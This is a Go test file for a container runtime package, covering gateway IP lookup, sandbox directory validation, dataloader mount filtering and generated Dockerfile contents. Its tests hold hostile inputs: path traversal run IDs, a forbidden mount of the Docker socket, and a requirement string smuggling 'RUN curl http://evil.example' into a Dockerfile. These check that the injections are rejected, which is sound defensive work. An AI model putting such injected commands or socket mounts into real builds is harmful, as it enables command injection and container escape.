package runtime

import (
	"errors"
	"net/netip"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/moby/moby/api/types/network"

	"github.com/qall-project/qall-daemon/server/internal/object"
)

func TestBridgeGatewayIP(t *testing.T) {
	tests := []struct {
		name    string
		netw    *network.Inspect
		want    string
		wantErr bool
	}{
		{
			name: "bridge network with gateway",
			netw: &network.Inspect{
				Network: network.Network{
					IPAM: network.IPAM{
						Driver: "default",
						Config: []network.IPAMConfig{
							{
								Subnet:  netip.MustParsePrefix("172.18.0.0/16"),
								Gateway: netip.MustParseAddr("172.18.0.1"),
							},
						},
					},
				},
			},
			want: "172.18.0.1",
		},
		{
			name: "no gateway configured",
			netw: &network.Inspect{
				Network: network.Network{
					IPAM: network.IPAM{Config: []network.IPAMConfig{}},
				},
			},
			wantErr: true,
		},
		{
			name:    "empty ipam config",
			netw:    &network.Inspect{},
			wantErr: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got, err := bridgeGatewayIP(tt.netw)

			if tt.wantErr {
				if err == nil {
					t.Fatalf("expected an error, got gateway %q", got)
				}
				return
			}

			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}

			if got != tt.want {
				t.Fatalf("got gateway %q, want %q", got, tt.want)
			}
		})
	}
}

func TestMappingSandboxDir(t *testing.T) {
	tests := []struct {
		name    string
		runID   string
		want    string
		wantErr bool
	}{
		{
			name:  "valid workflow run id",
			runID: "4f0b1f3a-7c2e-4b6d-9f8a-1a2b3c4d5e6f",
			want:  filepath.Join(HostSandboxDir, "4f0b1f3a-7c2e-4b6d-9f8a-1a2b3c4d5e6f"),
		},
		{
			name:    "empty run id is rejected",
			runID:   "",
			wantErr: true,
		},
		{
			name:    "path traversal is rejected",
			runID:   "..",
			wantErr: true,
		},
		{
			name:    "absolute path is rejected",
			runID:   "/etc",
			wantErr: true,
		},
		{
			name:    "nested separator is rejected",
			runID:   "run/aa",
			wantErr: true,
		},
		{
			name:    "backslash is rejected",
			runID:   `run\aa`,
			wantErr: true,
		},
		{
			name:    "control character is rejected",
			runID:   "run\x00aa",
			wantErr: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got, err := mappingSandboxDir(tt.runID)

			if tt.wantErr {
				if err == nil {
					t.Fatalf("expected an error for run id %q, got dir %q", tt.runID, got)
				}
				return
			}

			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}

			if got != tt.want {
				t.Fatalf("got dir %q, want %q", got, tt.want)
			}
		})
	}
}

func TestDataloaderLocalMounts(t *testing.T) {
	tests := []struct {
		name    string
		specs   []object.DataloaderSpec
		want    []localDataloaderMount
		wantErr bool
	}{
		{
			name:  "no specs",
			specs: nil,
			want:  nil,
		},
		{
			name: "file scheme source is stripped and dst is honored",
			specs: []object.DataloaderSpec{
				{Name: "local", Src: "file:///home/me/data", Dst: "data"},
			},
			want: []localDataloaderMount{{Source: "/home/me/data", Target: "/data"}},
		},
		{
			name: "bare absolute source is kept",
			specs: []object.DataloaderSpec{
				{Name: "local", Src: "/home/me/data", Dst: "/data/"},
			},
			want: []localDataloaderMount{{Source: "/home/me/data", Target: "/data"}},
		},
		{
			name: "same source at two destinations yields two mounts",
			specs: []object.DataloaderSpec{
				{Name: "a", Src: "file:///home/me/data", Dst: "data"},
				{Name: "b", Src: "/home/me/data", Dst: "data-bis"},
			},
			want: []localDataloaderMount{
				{Source: "/home/me/data", Target: "/data"},
				{Source: "/home/me/data", Target: "/data-bis"},
			},
		},
		{
			name: "identical bindings are deduplicated",
			specs: []object.DataloaderSpec{
				{Name: "a", Src: "file:///home/me/data", Dst: "data"},
				{Name: "b", Src: "/home/me/data/", Dst: "/data/"},
			},
			want: []localDataloaderMount{{Source: "/home/me/data", Target: "/data"}},
		},
		{
			name: "object storage sources are skipped",
			specs: []object.DataloaderSpec{
				{Name: "s3", Src: "s3://bucket/path", Dst: "bucket"},
				{Name: "gs", Src: "gs://bucket/path", Dst: "gcs"},
			},
			want: nil,
		},
		{
			name: "relative and empty sources are skipped",
			specs: []object.DataloaderSpec{
				{Src: ""},
				{Src: "  "},
				{Src: "relative/path"},
			},
			want: nil,
		},
		{
			name: "forbidden sources are skipped",
			specs: []object.DataloaderSpec{
				{Name: "root", Src: "file:///", Dst: "root"},
				{Name: "socket", Src: "/var/run/docker.sock", Dst: "docker"},
			},
			want: nil,
		},
		{
			name: "mixed sources",
			specs: []object.DataloaderSpec{
				{Name: "a", Src: "file:///home/me/data", Dst: "data"},
				{Name: "b", Src: "s3://bucket/path", Dst: "bucket"},
				{Name: "c", Src: "/opt/shared", Dst: "shared"},
				{Src: ""},
			},
			want: []localDataloaderMount{
				{Source: "/home/me/data", Target: "/data"},
				{Source: "/opt/shared", Target: "/shared"},
			},
		},
		{
			name: "dst is required",
			specs: []object.DataloaderSpec{
				{Name: "local", Src: "/home/me/data"},
			},
			wantErr: true,
		},
		{
			name: "dst cannot escape",
			specs: []object.DataloaderSpec{
				{Name: "local", Src: "/home/me/data", Dst: "../escape"},
			},
			wantErr: true,
		},
		{
			name: "reserved targets are rejected",
			specs: []object.DataloaderSpec{
				{Name: "local", Src: "/home/me/data", Dst: "workdir"},
			},
			wantErr: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got, err := dataloaderLocalMounts(tt.specs)

			if tt.wantErr {
				if err == nil {
					t.Fatalf("expected an error, got mounts %v", got)
				}

				var mountErr *DataloaderMountError
				if !errors.As(err, &mountErr) || mountErr.Stage != "mount-target" {
					t.Fatalf("expected a mount-target DataloaderMountError, got %v", err)
				}

				return
			}

			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}

			if !reflect.DeepEqual(got, tt.want) {
				t.Fatalf("got %v, want %v", got, tt.want)
			}
		})
	}
}

func TestTaskImageDockerfileDevInstallIsLockConstrained(t *testing.T) {
	dockerfile := taskImageDockerfile("python:3.13", "0.2.0", "/sdk", nil)

	for _, want := range []string{
		"FROM python:3.13\n",
		"COPY qall /qall-workspace/qall\n",
		"uv export --project /qall-workspace/qall --frozen --format requirements-txt" +
			" --no-hashes --no-dev --no-emit-workspace > /qall-constraints.txt",
		"uv tool install /qall-workspace/qall --python 3.13 --constraints /qall-constraints.txt",
		"RUN uv python install 3.13\n",
	} {
		if !strings.Contains(dockerfile, want) {
			t.Fatalf("dev-branch Dockerfile missing %q:\n%s", want, dockerfile)
		}
	}

	// The dev branch must never fall back to the floating PyPI install.
	if strings.Contains(dockerfile, "uv tool install qall") {
		t.Fatalf("dev-branch Dockerfile must not install qall from PyPI:\n%s", dockerfile)
	}
}

func TestTaskImageDockerfilePyPIInstallStaysFloating(t *testing.T) {
	dockerfile := taskImageDockerfile("python:3.13", "0.2.0", "", nil)

	for _, want := range []string{
		"uv tool install qall==0.2.0 --python 3.13",
		"ADD https://astral.sh/uv/install.sh /uv-install.sh\n",
	} {
		if !strings.Contains(dockerfile, want) {
			t.Fatalf("PyPI-branch Dockerfile missing %q:\n%s", want, dockerfile)
		}
	}

	// No lockfile is available on the PyPI path: no export, no constraints.
	for _, banned := range []string{"uv export", "--constraints"} {
		if strings.Contains(dockerfile, banned) {
			t.Fatalf("PyPI-branch Dockerfile must not contain %q:\n%s", banned, dockerfile)
		}
	}
}

func TestTaskImageDockerfileRequirementsFoldIntoToolInstall(t *testing.T) {
	dockerfile := taskImageDockerfile("python:3.13", "", "/sdk", []string{"numpy  pandas"})

	if !strings.Contains(dockerfile, " --with numpy --with pandas\n") {
		t.Fatalf("requirements not folded into the tool install:\n%s", dockerfile)
	}

	if !strings.Contains(dockerfile, "uv tool install /qall-workspace/qall --python 3.13 --constraints /qall-constraints.txt --with numpy --with pandas") {
		t.Fatalf("constraints and --with must coexist on the install line:\n%s", dockerfile)
	}
}

func TestTaskImageDockerfileStripsRequirementNewlines(t *testing.T) {
	dockerfile := taskImageDockerfile("python:3.13", "", "/sdk", []string{"numpy\nRUN curl http://evil.example"})

	if strings.Contains(dockerfile, "RUN curl") {
		t.Fatalf("newline injection not neutralised:\n%s", dockerfile)
	}
}
